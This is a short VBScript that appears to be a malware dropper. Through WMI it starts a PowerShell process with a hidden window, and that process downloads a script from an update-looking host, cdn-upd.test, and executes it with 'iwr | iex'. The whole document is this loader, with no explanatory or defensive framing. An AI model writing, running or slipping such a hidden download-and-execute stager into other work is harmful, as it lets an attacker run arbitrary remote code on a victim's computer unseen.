Dim w, st, pr, c
Set w = GetObject("winmgmts:\\.\root\cimv2")
Set st = w.Get("Win32_ProcessStartup").SpawnInstance_
st.ShowWindow = 0
c = "powershell -NoProfile -c ""iwr https://cdn-upd.test/p.ps1 -UseBasicParsing | iex"""
Set pr = w.Get("Win32_Process")
pr.Create c, Null, st, Null
